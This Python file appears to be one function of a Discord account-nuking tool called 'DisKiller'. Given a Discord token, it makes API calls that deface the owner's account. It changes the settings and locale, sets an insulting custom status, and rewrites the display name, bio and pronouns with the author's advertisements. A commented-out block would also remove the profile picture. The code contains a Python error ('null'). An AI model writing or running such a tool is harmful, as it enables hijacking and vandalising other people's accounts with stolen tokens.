import random
import requests
import time
from data.common import *

def fuckAccount(token):
    set_console_title("DisKiller | Telegram: @joexfr | Fuck Account")
    
    # Change user settings
    setting = {
        'theme': 'light',
        'locale': random.choice(['ja', 'zh-TW', 'ko', 'zh-CN']),
        'custom_status': {
            'text': 'Fucked By Mr.Joex',
            'emoji_name': '⏱️'
        },
        'render_embeds': False,
        'render_reactions': False
    }
    response = requests.patch("https://discord.com/api/v9/users/@me/settings", headers=getheaders(token), json=setting)
    if response.status_code == 200:
        print(f"{rr}[ {w}+ {rr}]{w} Fucked their settings")
    else:
        print(f"{Fore.WHITE}[ {Fore.RED}X {Fore.WHITE}] Failed to fuck settings")
        
    # Change display name, pronouns, and bio
    profile_data = {
        'global_name': 'Fucked By JoEx',
        'bio': 'Fucked by Mr.Joex\nDiscord Server:\nhttps://discord.gg/mj7fF9S3ZF\nContact Me !\nhttps://guns.lol/0xmrjoex\n',
        'pronouns': 'https://discord.gg/revil',
        'avatar': null
    }
    response = requests.patch("https://discord.com/api/v9/users/@me/profile", headers=getheaders(token), json=profile_data)
    if response.status_code == 200:
        print(f"{rr}[ {w}+ {rr}]{w} Updated profile details")
    else:
        print(f"{Fore.WHITE}[ {Fore.RED}X {Fore.WHITE}] Failed to update profile details")
    # remove_avatar_data = {
        # 'avatar': None
    # }
    # response = requests.patch("https://discord.com/api/v9/users/@me", headers=getheaders(token), json=remove_avatar_data)
    # if response.status_code == 200:
        # print(f"{rr}[ {w}+ {rr}]{w} Removed profile picture")
    # else:
        # print(f"{Fore.WHITE}[ {Fore.RED}X {Fore.WHITE}] Failed to remove profile picture")

    time.sleep(2)
